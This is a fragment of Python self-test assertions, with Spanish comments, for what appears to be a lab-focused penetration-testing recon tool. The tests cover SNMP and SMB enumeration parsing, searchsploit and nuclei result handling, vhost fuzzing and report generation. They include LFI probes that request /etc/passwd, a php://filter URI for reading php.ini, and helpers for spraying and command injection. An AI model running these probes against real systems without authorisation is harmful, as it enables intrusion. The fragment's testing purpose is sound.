    _ini_df = ("[PHP]\nallow_url_include = On\ndisable_functions = system,exec,passthru\n")
    _plan_df = _lfi_rce_plan(_parse_php_ini_flags(_ini_df))
    assert any("disable_functions" in t for t in _plan_df)
    # URI builder correcto
    assert _php_filter_uri_for("/etc/php/8.3/apache2/php.ini") == \
        "php://filter/convert.base64-encode/resource=/etc/php/8.3/apache2/php.ini"

    # A#3 SNMP loot parser: sysContact email + LanMgr users + software
    _snmp_out = (
        "SNMPv2-MIB::sysContact.0 = STRING: mrb3n@inlanefreight.htb\n"
        "1.3.6.1.4.1.77.1.2.25.1.1.4 = STRING: \"Administrator\"\n"
        "1.3.6.1.4.1.77.1.2.25.1.1.5 = STRING: \"svc_sql\"\n"
        "1.3.6.1.2.1.25.6.3.1.2.1 = STRING: \"proftpd-basic_1.3.5c-2\"\n"
        "1.3.6.1.2.1.25.6.3.1.2.2 = STRING: \"openssh-server 7.4p1\"\n")
    _loot = _parse_snmp_loot(_snmp_out)
    assert "mrb3n@inlanefreight.htb" in _loot["emails"]
    assert "Administrator" in _loot["users"] and "svc_sql" in _loot["users"]
    assert any("proftpd-basic" in sw for sw in _loot["software"])
    assert _loot["raw_lines"] == 5

    # A#6 Unified identity pool: normalización (email local, DOM\user, dedup case-insensitive)
    _norm = _normalize_identities([
        "cry0l1t3@inlanefreight.htb",
        "INLANEFREIGHT\\Administrator",
        "administrator",   # dedup case-insensitive con la anterior
        "",                # vacío → fuera
        "S-1-5-21-123",    # SID → fuera
        "svc$",            # cuenta de equipo → dentro
        "bo bo",           # espacio → fuera
    ])
    assert _norm == ["cry0l1t3", "Administrator", "svc$"]

    # Sanity: todas las helpers nuevas se importan sin fallar
    for _fn in (_ver_tuple, _ver_lt, _banner_cves, _parse_spf_record, _spf_internal_ips,
                _txt_providers, _cloud_storage_hits, _takeover_from_cname, _idor_candidates,
                _is_upload_form, _upload_bypass_tips, _verb_tamper_tips, _cmdi_candidates,
                _cmdi_tips, _classify_mx, _mail_stack_tips, _parse_nfs_ls,
                _nfs_sensitive_files_from_ls, _parse_mail_ssl_cert, _parse_mail_capabilities,
                _ipmi_vendor_from_text, _ipmi_vendor_tips, _ipmi_vendor_src, _parse_badpwd_from_users,
                _safe_spray_plan, _format_spray_plan, _parse_php_ini_flags, _lfi_rce_plan,
                _php_filter_uri_for, _parse_snmp_loot, _normalize_identities,
                _policy_filter_pipeline, _best_login_form, _hydra_form_string):
        assert callable(_fn)
    # --nuclei: parseo del jsonl (tolerante a líneas no-JSON) + orden/mapeo de severidad
    _nuclei_jsonl = "\n".join([
        json.dumps({"template-id": "tls-version", "info": {"name": "TLS", "severity": "low"}, "matched-at": "x:443"}),
        "banner no-json de nuclei",
        json.dumps({"template-id": "CVE-2021-1234", "info": {"name": "RCE", "severity": "critical"}, "matched-at": "http://x/"}),
        json.dumps({"template-id": "exposed-panel", "info": {"name": "Panel", "severity": "medium"}, "host": "http://x/adm"}),
    ])
    _ns = _nuclei_summary(_nuclei_jsonl)
    assert [h["id"] for h in _ns] == ["CVE-2021-1234", "exposed-panel", "tls-version"]  # critica<media<info
    assert _ns[0]["sev"] == "critica" and _ns[2]["sev"] == "info" and _ns[2]["raw"] == "low"
    assert _ns[1]["at"] == "http://x/adm"      # cae a 'host' si no hay matched-at
    assert _nuclei_summary("") == [] and _nuclei_summary("solo texto") == []
    assert _extract_emails_comments("contact: 1337testing@inlanefreight.htb por favor")[0] == \
        ["1337testing@inlanefreight.htb"]
    assert _extract_emails_comments("<!-- Remember to change the API key to abc123 -->")[1] == \
        ["Remember to change the API key to abc123"]
    assert _extract_emails_comments("<!--\n  multilinea\n  de verdad\n-->")[1] == ["multilinea\n  de verdad"]
    assert _extract_emails_comments("sin nada de esto") == ([], [])
    assert _extract_emails_comments("a@b.com y a@b.com repetido")[0] == ["a@b.com"]  # dedup
    # Caso real: el truco de ocultar CSS de navegadores viejos en un comentario HTML
    # ('<style><!-- selector { prop:valor; } --></style>') NO debe contar como comentario
    # sospechoso — cero valor de seguridad, puro ruido 'alta' (y encima ganaba el Quick Win #1).
    assert _extract_emails_comments(
        "<!-- body { color:#000000; background-color:#0072C6; margin:0; } "
        "#container { margin-left:auto; margin-right:auto; text-align:center; } -->"
    )[1] == []
    # un comentario normal que MENCIONA llaves sin ser una regla CSS completa sigue contando
    assert _extract_emails_comments("<!-- TODO: fix the {placeholder} before prod -->")[1] == \
        ["TODO: fix the {placeholder} before prod"]
    # --crawl: parámetros (script, param) vistos DENTRO de un .js — katana (-jc) no ejecuta JS,
    # así que un string literal como 'index.php?referer=' (base de una URL de tracking construida
    # en runtime) nunca se visita por sí solo como URL en el crawling. Caso real: exactamente este
    # patrón en un .js minificado de un lab resultó ser un LFI de libro. Ver _lfi_probe.
    assert _extract_js_params('t)},n.p="http://vulnnet.thm/index.php?referer=",n(') == \
        [("/index.php", "referer")]
    assert _extract_js_params("sin nada de esto") == []
    assert _extract_js_params("a.php?x=1 y luego otra vez a.php?x=2") == [("a.php", "x")]   # dedup
    assert _extract_js_params("b.php?y=1 c.asp?z=2") == [("b.php", "y"), ("c.asp", "z")]
    # host de TERCEROS citado dentro del .js (un CDN, un tracker...) → el host se descarta, solo
    # queda la ruta: _lfi_probe nunca debe acabar probando contra ese dominio ajeno.
    assert _extract_js_params('window.location="https://evil.example.com/track.php?referer="') == \
        [("/track.php", "referer")]
    # _lfi_probe: confirma con la firma REAL de /etc/passwd (nunca con un 200 vacío/200-a-todo).
    # Prueba primero la ruta absoluta y, si no cuela, el traversal relativo — se para en el
    # primer acierto (no gasta el 2º payload si el 1º ya confirmó).
    _lfi_calls = []

    def _fake_lfi_get(u, host=None, timeout=8, **kw):
        _lfi_calls.append(u)
        if u.endswith("?referer=/etc/passwd"):
            return 200, {}, "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1::/usr/sbin:/usr/sbin/nologin\n"
        return 200, {}, "<html>no encontrado</html>"

    _real_http_get_lfi = _http_get
    globals()["_http_get"] = _fake_lfi_get
    try:
        _hit = _lfi_probe("http://vulnnet.thm:80/", "index.php", "referer")
    finally:
        globals()["_http_get"] = _real_http_get_lfi
    assert _hit == ("http://vulnnet.thm:80/index.php?referer=/etc/passwd", "/etc/passwd")
    assert _lfi_calls == ["http://vulnnet.thm:80/index.php?referer=/etc/passwd"]
    # sin ningún acierto real → None, habiendo probado AMBOS payloads
    _lfi_calls2 = []
    globals()["_http_get"] = lambda u, host=None, timeout=8, **kw: (_lfi_calls2.append(u), (200, {}, "nada aquí"))[1]
    try:
        assert _lfi_probe("http://x.com/", "a.php", "file") is None
    finally:
        globals()["_http_get"] = _real_http_get_lfi
    assert len(_lfi_calls2) == 2
    # un 200 que NO trae la firma exacta (p. ej. un WAF con 200-a-todo, o la palabra "root" suelta
    # sin el patrón ':0:0:') tampoco cuela — nunca un falso positivo por un simple 200
    globals()["_http_get"] = lambda u, host=None, timeout=8, **kw: (200, {}, "aquí pone root pero sin el patrón real")
    try:
        assert _lfi_probe("http://x.com/", "a.php", "file") is None
    finally:
        globals()["_http_get"] = _real_http_get_lfi
    _vh = [("x.local", [{"host": "app.x.local", "status": "-", "length": "-"},
                        {"host": "dev.x.local", "status": "-", "length": "-"}])]
    assert fp_vhost_web("10.0.0.1", [], _vh)["findings"] == []               # sin webs: no hay nada que fingerprintear
    # chown: sin SUDO_UID no hay usuario real que devolver (no-op, no revienta)
    _su = os.environ.pop("SUDO_UID", None)
    assert _real_user_ids() is None
    if _su is not None:
        os.environ["SUDO_UID"] = _su
    rid_out = ("SMB 10.10.10.10 445 DC01 500: HTB\\Administrator (SidTypeUser)\n"
               "SMB 10.10.10.10 445 DC01 501: HTB\\Guest (SidTypeUser)\n"
               "SMB 10.10.10.10 445 DC01 512: HTB\\Domain Admins (SidTypeGroup)")
    assert re.findall(r"\d+:\s+[^\s\\]+\\(.+?)\s+\(SidTypeUser\)", rid_out) == ["Administrator", "Guest"]
    assert _h("<script>") == "&lt;script&gt;"
    fb = _html_findings_block([("alta", "x"), ("info", "y")])
    assert fb.index("ALTA") < fb.index("INFO")                          # ordenado por severidad

    # searchsploit: construcción de términos y parseo de JSON (sin tocar la red)
    assert _ss_terms("OpenSSH", "8.2p1") == ["OpenSSH 8.2p1", "OpenSSH 8.2"]
    assert _ss_terms("vsftpd", "3.0.3") == ["vsftpd 3.0.3", "vsftpd 3.0"]
    # #67: producto COMPLETO con ambas versiones ANTES de caer a la 1ª palabra ("más específico
    # primero"); antes salía 'Foo 1.2.3' (1ª palabra) antes que 'Foo Bar 1.2' (producto completo).
    assert _ss_terms("Foo Bar", "1.2.3") == ["Foo Bar 1.2.3", "Foo Bar 1.2", "Foo 1.2.3", "Foo 1.2"]
    # "apache" es vendor genérico: NO cae al nombre a secas ("Apache 2.4.x" cuela
    # Tomcat/mod_ssl/CXF/Xerces, nada que ver) → se queda en "Apache httpd ...".
    assert _ss_terms("Apache httpd", "2.4.29") == ["Apache httpd 2.4.29", "Apache httpd 2.4"]
    assert _ss_terms("Apache httpd", "") == ["Apache httpd"]
    assert "Apache" not in _ss_terms("Apache Tomcat", "9.0.30")          # Tomcat se queda específico
    assert _ss_terms("", "1.0") == []
    # mega-vendor genérico: nunca cae al nombre a secas ("Microsoft" → 2000+ ruido)
    assert _ss_terms("Microsoft Windows netbios-ssn", "") == ["Microsoft Windows netbios-ssn"]
    assert _ss_terms("Microsoft SQL Server 2019", "15.00.2000.00") == \
        ["Microsoft SQL Server 2019 15.00.2000.00", "Microsoft SQL Server 2019 15.00"]
    assert "Microsoft" not in _ss_terms("Microsoft Windows RPC", "")
    # "Cloudflare http proxy" (nmap -sV tras su WAF) a secas colaba EDB-50805 (Cloudflare
    # WARP, cliente de escritorio Windows) — visto en vivo contra HostGator LATAM
    assert _ss_terms("Cloudflare http proxy", "") == ["Cloudflare http proxy"]
    # M2: ".NET Message Framing" (ADWS 9389/mc-nmf de un DC) a secas colaba 269 exploits de .NET
    # sin relación como hallazgo [alta] — visto en vivo contra tombwatcher. Solo el producto COMPLETO
    # se busca (0 hits reales), nunca el ".NET" suelto.
    assert _ss_terms(".NET Message Framing", "") == [".NET Message Framing"]
    assert ".NET" not in _ss_terms(".NET Message Framing", "")
    ssj = ('{"RESULTS_EXPLOIT":[{"Title":"vsftpd 2.3.4 - Backdoor Command Execution",'
           '"EDB-ID":"17491","Path":"/x","Platform":"unix","Type":"remote"}]}')
    pss = _ss_parse(ssj)
    assert pss and pss[0]["edb"] == "17491" and pss[0]["title"].startswith("vsftpd")
    assert pss[0]["sev"] == "critica"                                   # backdoor/command exec → crítica
    assert _ss_parse("basura sin json") == [] and _ss_parse("") == []
    # _ss_parse dedupe por EDB-ID: confirmado en un run real contra un término genérico
    # ('Microsoft Windows RPC') que searchsploit -j puede devolver el MISMO EDB-ID dos
    # veces dentro de RESULTS_EXPLOIT — sin dedupe se cuela dos veces en la lista Y en
    # el conteo "N exploits" (que usa len() directo). Se queda la 1ª aparición.
    _dup_ssj = ('{"RESULTS_EXPLOIT":['
                '{"Title":"A - Net-NTLMv2 Reflection","EDB-ID":"45562","Type":"remote"},'
                '{"Title":"B - otro exploit","EDB-ID":"69","Type":"remote"},'
                '{"Title":"A - Net-NTLMv2 Reflection","EDB-ID":"45562","Type":"remote"}]}')
    _dup_pss = _ss_parse(_dup_ssj)
    assert len(_dup_pss) == 2 and [e["edb"] for e in _dup_pss] == ["45562", "69"]
    # sin EDB-ID (Codes vacío): dedupe por título en vez de colapsar todo a key=""
    _noedb_ssj = ('{"RESULTS_EXPLOIT":['
                  '{"Title":"X","Codes":"","Type":"remote"},'
                  '{"Title":"Y","Codes":"","Type":"remote"}]}')
    assert len(_ss_parse(_noedb_ssj)) == 2
    # #32/#33/#38: 'Codes' (CVE/MSB) es un campo APARTE del EDB-ID (antes 'Codes' se usaba como
    # fallback del id, corrompiendo 'searchsploit -x'); 'Verified' se expone como bool.
    _cv_ssj = ('{"RESULTS_EXPLOIT":[{"Title":"Foo RCE","EDB-ID":"12345","Codes":"CVE-2021-1234;CVE-2021-1235",'
               '"Verified":"1","Path":"/x","Platform":"linux","Type":"remote"}]}')
    _cv = _ss_parse(_cv_ssj)[0]
    assert _cv["edb"] == "12345" and _cv["codes"] == "CVE-2021-1234;CVE-2021-1235" and _cv["verified"] is True
    # sin EDB-ID pero con Codes: el id NO se contamina con los CVE (#38); dedupe por Codes.
    _onlycodes = _ss_parse('{"RESULTS_EXPLOIT":[{"Title":"Z","Codes":"CVE-2020-0001","Type":"remote"}]}')[0]
    assert _onlycodes["edb"] == "" and _onlycodes["codes"] == "CVE-2020-0001"

    # vuln_search: el mismo product+version puede salir en tcp Y udp con el MISMO número
    # de puerto (confirmado en un run real: 'Simple DNS Plus' en 53/tcp y 53/udp) — las
    # líneas de exploits.py agrupan por (product, version) sin mirar el protocolo, así que
    # sin dedupe el puerto se repetía en la etiqueta "(53,53)". nxc/searchsploit mockeados
    # (sin red): basta con que 'ports' salga deduplicado.
    _real_have, _real_ss1 = have, searchsploit_one
    globals()["have"] = lambda name: True
    globals()["searchsploit_one"] = lambda term: []
    try:
        _dns_svcs = [{"port": 53, "proto": "tcp", "name": "domain", "product": "Simple DNS Plus",
                      "version": "", "extrainfo": "", "scripts": {}},
                     {"port": 53, "proto": "udp", "name": "domain", "product": "Simple DNS Plus",
                      "version": "", "extrainfo": "", "scripts": {}}]
        _dns_vulns = vuln_search(_dns_svcs)
    finally:
        globals()["have"], globals()["searchsploit_one"] = _real_have, _real_ss1
    assert _dns_vulns and _dns_vulns[0]["ports"] == [53]                 # no [53, 53]
    # vhost catch-all: el hit cuya firma == la del control (Host aleatorio) se descarta
    _vh_hits = [{"host": "real.x"}, {"host": "catch.x"}]
    _vh_sig = {"real.x": (200, 120, "A"), "catch.x": (301, 20, "B")}
    assert _drop_catchall(_vh_hits, (301, 20, "B"), lambda h: _vh_sig[h["host"]]) == [{"host": "real.x"}]
    assert _drop_catchall(_vh_hits, (None, 0, ""), lambda h: _vh_sig[h["host"]]) == _vh_hits  # sin baseline: no filtra

    # fuzz_vhost lee el campo 'host' del registro de ffuf (la cabecera Host REAL enviada), no
    # 'input.FUZZ': con -ac este puede traer basura de autocalibración (pkg/output/file_json.go: 'host').
    _real_rff, _real_vs = globals()["run_ffuf"], globals()["_vhost_sig"]
    globals()["run_ffuf"] = lambda *a, **kw: [
        {"input": {"FUZZ": "admindWbVpRap"}, "host": "dev.box.htb", "status": 200, "length": 50},
        {"input": {"FUZZ": "www"}, "status": 200, "length": 51}]      # sin 'host' → red de seguridad
    globals()["_vhost_sig"] = lambda ip, p, host, max_bytes=65536: (404, 5, "x") if host.endswith(".box.htb") and host.split(".")[0] not in ("dev", "www") else (200, 50, host)
    try:
        _vh_out = fuzz_vhost("10.0.0.1", {"port": 80, "tunnel": "", "name": "http"}, "box.htb", "/tmp/wl", Path(tempfile.mkdtemp()))
    finally:
        globals()["run_ffuf"], globals()["_vhost_sig"] = _real_rff, _real_vs
    assert [h["host"] for h in _vh_out] == ["dev.box.htb", "www.box.htb"], _vh_out
    # _http_get conserva el cuerpo de un 4xx/5xx (GraphQL 400, firma de vhost, filtro -fs)
    import io as _io_hg
    import urllib.error as _ue
    import urllib.request as _ur

    class _FakeOpener:
        def open(self, req, timeout=None):
            raise _ue.HTTPError(req.full_url, 400, "Bad Request", {"Content-Type": "application/json"},
                                _io_hg.BytesIO(b'{"errors":[{"message":"Must provide query string."}]}'))
    _real_bo = _ur.build_opener
    _ur.build_opener = lambda *h: _FakeOpener()
    try:
        _hg = _http_get("http://x/graphql")
    finally:
        _ur.build_opener = _real_bo
    assert _hg[0] == 400 and "Must provide query string" in _hg[2], _hg
    assert _hg[1].get("content-type") == "application/json"

    # fuzz_subdomains: _dig_a_ips descarta la(s) línea(s) de CNAME intermedio (acaban en '.',
    # nunca son una IP) y se queda solo con el/los registro(s) A finales. Puro, sin red.
    assert _dig_a_ips("mail.example.com.\n10.1.1.1\n") == ["10.1.1.1"]
    assert _dig_a_ips("") == [] and _dig_a_ips(None) == []
    _real_rc_dns = run_capture
    _tmp_dnswl = Path(tempfile.mkdtemp()) / "subs.txt"
    _tmp_dnswl.write_text("admin\ndev\ntest\n")
    try:
        # caso normal: 'admin' resuelve, el resto (y el control aleatorio) da NXDOMAIN — ni
        # rastro de wildcard, así que 'admin' es un hallazgo real.
        def _fake_rc_ok(cmd, timeout=None, **kw):
            name = cmd[5]
            return (0, "10.0.0.5\n") if name.startswith("admin.") else (0, "")
        globals()["run_capture"] = _fake_rc_ok
        _sub_hits = fuzz_subdomains("x.test", str(_tmp_dnswl))
        assert _sub_hits == [{"host": "admin.x.test", "ips": ["10.0.0.5"]}], _sub_hits

        # wildcard DNS: TODO resuelve a la misma IP (incluido el control) → _drop_catchall
        # tira hasta 'admin', que si no sería un falso positivo.
        globals()["run_capture"] = lambda cmd, timeout=None, **kw: (0, "10.0.0.9\n")
        assert fuzz_subdomains("x.test", str(_tmp_dnswl)) == []

        # DNS inalcanzable: el propio control falla (rc != 0) → ni se intenta barrer la
        # wordlist entera (todas fallarían igual; sería tiempo tirado) y devuelve [].
        globals()["run_capture"] = lambda cmd, timeout=None, **kw: (1, "")
        assert fuzz_subdomains("x.test", str(_tmp_dnswl)) == []
    finally:
        globals()["run_capture"] = _real_rc_dns

    # fp_subdomains_active: --no-vhost-fuzz la salta entera (misma categoría de fuzzing por
    # diccionario que la Fase 7 — un scope con subdominios tasados se salta las dos a la vez).
    assert fp_subdomains_active("10.0.0.1", ["x.test"], None, str(_tmp_dnswl),
                                no_vhost_fuzz=True).get("active_subdomains") is None
    _real_have_dns, _real_rc_dns2 = have, run_capture
    globals()["have"] = lambda name: True

    def _fake_rc_active(cmd, timeout=None, **kw):
        if cmd[:2] == ["dig", "NS"]:
            return 0, "ns1.x.test.\n"   # el resolutor del sistema SÍ conoce el dominio
        name = cmd[5]
        return (0, "10.0.0.5\n") if name.startswith("admin.") else (0, "")
    globals()["run_capture"] = _fake_rc_active
    try:
        _fpa = fp_subdomains_active("10.0.0.1", ["x.test"], None, str(_tmp_dnswl))
    finally:
        globals()["have"], globals()["run_capture"] = _real_have_dns, _real_rc_dns2
    assert _fpa["active_subdomains"] == ["admin.x.test"], _fpa
    assert any("DNS activo" in f[1] for f in _fpa["findings"])
    # dedup web (#5): un HTTP que redirige a la HTTPS DEL MISMO host/puerto abierto es espejo; a
    # OTRO host (SSO externo) o a un puerto https que no está abierto NO lo es (se conserva el puerto).
    _wm = [fake(name="http", port=80), fake(name="https", port=443)]
    assert _mirror_map(_wm, lambda p: "https://tgt/" if p["port"] == 80 else "", ["tgt"]) == {80: 443}
    assert _mirror_map(_wm, lambda p: "", ["tgt"]) == {}
    assert _mirror_map([fake(name="http", port=80)], lambda p: "https://tgt/", ["tgt"]) == {}   # sin https abierto
    assert _mirror_map(_wm, lambda p: "https://sso.vendor.com/login" if p["port"] == 80 else "", ["tgt"]) == {}   # otro host
    assert _mirror_map(_wm, lambda p: "https://tgt:9443/" if p["port"] == 80 else "", ["tgt"]) == {}   # puerto no abierto
    _wm3 = [fake(name="http", port=80), fake(name="https", port=8443)]
    assert _mirror_map(_wm3, lambda p: "https://tgt:8443/" if p["port"] == 80 else "", ["tgt"]) == {80: 8443}
    # TEMA 6/Prioridad 2: _redirect_hostnames — un redirect raíz a OTRO host de TLD de
    # laboratorio es candidato a vhost (Fase 7); a un dominio de verdad ajeno (CDN/SSO externo),
    # al propio objetivo o a una IP desnuda, NO (ruido/objetivo ya conocido, no un hallazgo).
    assert _redirect_hostnames(_wm, lambda p: "https://login.corp.local/sso" if p["port"] == 80 else "",
                               ["tgt"]) == ["login.corp.local"]
    assert _redirect_hostnames(_wm, lambda p: "https://sso.vendor.com/login" if p["port"] == 80 else "",
                               ["tgt"]) == []   # TLD real ajeno al objetivo — no se adivina
    assert _redirect_hostnames(_wm, lambda p: "https://tgt.corp.local/" if p["port"] == 80 else "",
                               ["tgt.corp.local"]) == []   # ya es el propio objetivo, no es nuevo
    assert _redirect_hostnames(_wm, lambda p: "https://10.0.0.9/" if p["port"] == 80 else "", ["tgt"]) == []
    assert _redirect_hostnames(_wm, lambda p: "", ["tgt"]) == []
    assert _redirect_hostnames(_wm, lambda p: "/login", ["tgt"]) == []   # relativo, sin host
    # dos puertos redirigiendo a hosts de laboratorio DISTINTOS → ambos, deduplicados y ordenados
    _wm4 = [fake(name="http", port=80), fake(name="http-alt", port=8080)]
    assert _redirect_hostnames(_wm4, lambda p: "https://b.lab.htb/" if p["port"] == 80
                               else "https://a.lab.htb/", ["tgt"]) == ["a.lab.htb", "b.lab.htb"]
    # primary_web_ports: devuelve también esos hostnames de redirect (3er elemento) —
    # el único punto real donde se llama a _http_get, de ahí el monkeypatch.
    _real_hget_pwp = _http_get
    globals()["_http_get"] = lambda u, timeout=8, method="GET", **kw: (
        (301, {"location": "https://admin.lab.htb/"}, "") if ":80/" in u else (200, {}, ""))
    try:
        _pwp_fp, _pwp_mirrors, _pwp_redirs = primary_web_ports(
            "10.0.0.9", [fake(name="http", port=80), fake(name="https", port=443)], ["10.0.0.9"])
    finally:
        globals()["_http_get"] = _real_hget_pwp
    assert _pwp_redirs == ["admin.lab.htb"], _pwp_redirs
    assert _pwp_mirrors == {}, _pwp_mirrors   # admin.lab.htb != tgt → no es espejo, los 2 puertos siguen primarios
    assert len(_pwp_fp) == 2
    # heurística de criticidad
    assert _exploit_severity("Remote Code Execution", "remote") == "critica"
    assert _exploit_severity("Local Privilege Escalation", "local") == "alta"
    assert _exploit_severity("SQL Injection", "webapps") == "alta"
    assert _exploit_severity("Denial of Service (DoS)", "dos") == "baja"
    assert _exploit_severity("Reflected XSS", "webapps") == "media"
    assert _exploit_severity("Something generic remote", "remote") == "alta"
    # #65: 'rce'/'sqli' se emparejan por PALABRA COMPLETA, no substring — 'source'/'force'/'mysqli'
    # ya no inflan la severidad. (Antes 'Source Code Disclosure' daba 'critica' por el 'rce' de
    # 'source', y 'MySQLi Extension' daba 'alta' por el 'sqli' de 'mysqli'.)
    assert _exploit_severity("WordPress Plugin - Source Code Disclosure", "webapps") == "media"
    assert _exploit_severity("App - Admin Brute Force", "webapps") == "media"
    assert _exploit_severity("PHP MySQLi Extension Notice", "webapps") == "media"
    assert _exploit_severity("Service - RCE in handler", "remote") == "critica"   # 'rce' palabra entera SÍ
    assert _exploit_severity("Login SQLi auth bypass", "webapps") == "alta"       # 'sqli' palabra entera SÍ

    fprs = [{"proto": "smb", "title": "SMB", "ports": [445],
             "steps": [{"cmd": "smbclient -N -L //x", "ok": True, "output": "share", "note": "n"}],
             "findings": [("alta", "share READ")], "next": ["do X"], "missing": ["smbmap"]},
            {"proto": "whois", "title": "WHOIS", "ports": [],   # ports=[]: fp_whois/fp_ctlogs (ligados
             "steps": [], "findings": [("info", "WHOIS x.com — registrador: Foo")],   # al dominio, no a un puerto)
             "next": [], "missing": []}]
    vlns = [{"ports": [21], "service": "ftp", "product": "vsftpd", "version": "2.3.4",
             "term": "vsftpd 2.3.4", "exploits": [{"title": "vsftpd 2.3.4 - Backdoor Command Execution",
             "edb": "17491", "path": "/x", "platform": "unix", "type": "remote", "sev": "critica"}]}]
    # web_hits con clave int (puerto, Fase 6) y str "fqdn:puerto" (Fase 7b, dir-fuzz por vhost)
    web_fix = {80: [{"path": "admin", "status": 200, "length": 12},
                    {"path": "login", "status": 302, "length": 0, "redir": "/sso/signin"}],   # #1: redirect de ffuf
               "dev.inlanefreight.htb:80": [{"path": "secret", "status": 200, "length": 7}]}
    vhost_fix = [("inlanefreight.htb", [{"host": "dev.inlanefreight.htb", "status": 200, "length": 9}])]
    doc = build_html("10.10.10.10", ports, host, fprs, vlns, ["inlanefreight.htb"],
                     web_fix, vhost_fix, None, "2026-01-01 00:00")
    assert "Puerto 80 — directorios" in doc and "vhost dev.inlanefreight.htb:80 — directorios" in doc
    assert "→ /sso/signin" in doc   # #1: el destino del redirect de ffuf se muestra en la tabla
    for needle in ("<!DOCTYPE html>", "palantir", "SMB", "share READ", "/admin",
                   "dev.inlanefreight.htb", "10.10.10.10", "EDB-17491", "searchsploit",
                   "badge critica", "CRITICA", "Criticidad"):
        assert needle in doc, f"falta '{needle}' en el HTML"
    assert doc.count("<details") >= 4
    assert "Quick wins" in doc   # fprs tiene un hallazgo 'alta' → debe salir la caja
    assert 'class="tip"' in doc and "NETLOGON" in doc   # "share READ" trae su tip (qué hacer A MANO)
    assert "WHOIS" in doc and "registrador: Foo" in doc   # footprint con ports=[] (fp_whois/fp_ctlogs) también sale
    # #2: _fmt_size → 'n/d' para el placeholder '-'/vacío; 'N b' para numéricos.
    assert _fmt_size("-") == "n/d" and _fmt_size("") == "n/d" and _fmt_size(None) == "n/d"
    assert _fmt_size(0) == "0 b" and _fmt_size(1234) == "1234 b"
    # #1/#2/#3/#4 en build_html: vhosts duplicados por dominio, length '-', UDP open|filtered y un
    # EDB compartido entre dos filas de producto.
    _ports34 = [{"port": 445, "proto": "tcp", "state": "open", "name": "microsoft-ds", "product": "", "version": "", "extrainfo": "", "tunnel": "", "banner": "", "scripts": {}},
                {"port": 161, "proto": "udp", "state": "open|filtered", "name": "snmp", "product": "", "version": "", "extrainfo": "", "tunnel": "", "banner": "", "scripts": {}}]
    _edb = {"edb": "999", "sev": "alta", "title": "X", "path": "/a", "platform": "linux", "type": "webapps"}
    _vln34 = [{"ports": [80], "service": "http", "product": "Foo", "version": "1", "term": "Foo", "exploits": [dict(_edb)]},
              {"ports": [80], "service": "http", "product": "Foo lib", "version": "1", "term": "Foo lib", "exploits": [dict(_edb)]}]
    _vh34 = [("x.htb", [{"host": "a.x.htb", "status": 200, "length": 10}]),
             ("x.htb", [{"host": "b.x.htb", "status": 200, "length": "-"}])]
    _doc34 = build_html("1.2.3.4", _ports34, {}, [], _vln34, ["x.htb"], {}, _vh34, None, "2026-01-01 00:00")
    assert _doc34.count("vhosts (x.htb)") == 1, "vhosts del mismo dominio deben fusionarse (#1)"
    assert "- b</td>" not in _doc34 and "n/d" in _doc34                 # #2: placeholder como n/d, no '- b'
    assert "<th>Estado</th>" in _doc34 and "open|filtered" in _doc34    # #3: columna de estado
    assert 'Exploits conocidos (searchsploit) <span class="pill">1</span>' in _doc34, "pill de exploits debe contar EDB distintos (#4)"

    # Informe PRELIMINAR (pre-fuzzing): banner + meta-refresh solo con preliminary=True
    doc_pre = build_html("10.10.10.10", ports, host, fprs, vlns, ["inlanefreight.htb"],
                         {}, [], None, "2026-01-01 00:00", preliminary=True)
    assert 'http-equiv="refresh"' in doc_pre and "Informe preliminar" in doc_pre
    assert "· preliminar" in doc_pre
    assert 'http-equiv="refresh"' not in doc and 'class="prelim"' not in doc   # el definitivo no los lleva
    md_pre = build_markdown("10.10.10.10", ports, host, fprs, vlns, [], {}, [], None,
                            "2026-01-01 00:00", preliminary=True)
    assert "Informe preliminar" in md_pre and "preliminar (fuzzing en curso)" in md_pre

    # Regresión: con --no-fuzz el fuzzing NUNCA se lanza, así que el aviso "preliminar" no
    # puede decir que "sigue en marcha" (bug real: con --no-fuzz la página se quedaba
    # anunciando una fase que jamás iba a correr, mientras footprint/credenciales —lo que de
    # verdad faltaba— terminaban). Con no_fuzz=True, ni el HTML ni el MD mencionan fuzzing.
    doc_pre_nf = build_html("10.10.10.10", ports, host, fprs, vlns, ["inlanefreight.htb"],
                            {}, [], None, "2026-01-01 00:00", preliminary=True, no_fuzz=True)
    assert 'http-equiv="refresh"' in doc_pre_nf and "Informe preliminar" in doc_pre_nf
    assert "--no-fuzz" in doc_pre_nf   # dice POR QUÉ no hay fuzzing...
    assert "fuzzing web/vhost" not in doc_pre_nf and "sigue en marcha" not in doc_pre_nf   # ...pero no que "siga en marcha"
    assert "recon en curso" in doc_pre_nf and "fuzzing en curso" not in doc_pre_nf
    md_pre_nf = build_markdown("10.10.10.10", ports, host, fprs, vlns, [], {}, [], None,
                               "2026-01-01 00:00", preliminary=True, no_fuzz=True)
    assert "--no-fuzz" in md_pre_nf
    assert "fuzzing web/vhost" not in md_pre_nf and "sigue en marcha" not in md_pre_nf

    # Regresión REAL (operador real: "pone que había 32 quick wins pero salen menos"): las 3
    # vistas (terminal/HTML/Markdown) recortan la lista de Quick Wins (12/12/15) pero la
    # CABECERA siempre muestra el total sin recortar — sin avisar de los que faltan, parecía que
    # el informe se había comido hallazgos. El terminal (render_quick_wins) ya avisaba ("… y N
    # más"); HTML y Markdown no.
    _many_fprs = [{"proto": f"svc{i}", "title": f"SVC{i}", "ports": [], "steps": [],
                   "findings": [("critica", f"hallazgo crítico número {i}")], "next": [], "missing": []}
                  for i in range(20)]
    _doc_many = build_html("10.0.0.1", [], {}, _many_fprs, [], [], {}, [], None, "2026-01-01 00:00")
    assert 'Quick wins <span class="ct">(20)</span>' in _doc_many, _doc_many   # cabecera: total sin recortar
    assert "… y 8 más" in _doc_many, _doc_many   # 20 - 12 = 8
    _md_many = build_markdown("10.0.0.1", [], {}, _many_fprs, [], [], {}, [], None, "2026-01-01 00:00")
    assert "## ★ Quick wins (20)" in _md_many, _md_many
    assert "… y 5 más" in _md_many, _md_many     # 20 - 15 = 5

    # #22 (operador real): el hostname de la CABECERA no puede ser una zona DNS que AD crea sola
    # (DomainDnsZones/ForestDnsZones/_msdcs). Sauna salía titulada 'domaindnszones.egotistical-bank
    # .local' en vez de 'sauna...' solo porque ordena antes alfabéticamente. _is_ad_dns_artifact las
    # descarta como ETIQUETA de host (el FQDN sigue en la línea /etc/hosts, que es válida).
    assert _is_ad_dns_artifact("DomainDnsZones.egotistical-bank.local")
    assert _is_ad_dns_artifact("forestdnszones.corp.local") and _is_ad_dns_artifact("_msdcs.corp.local")
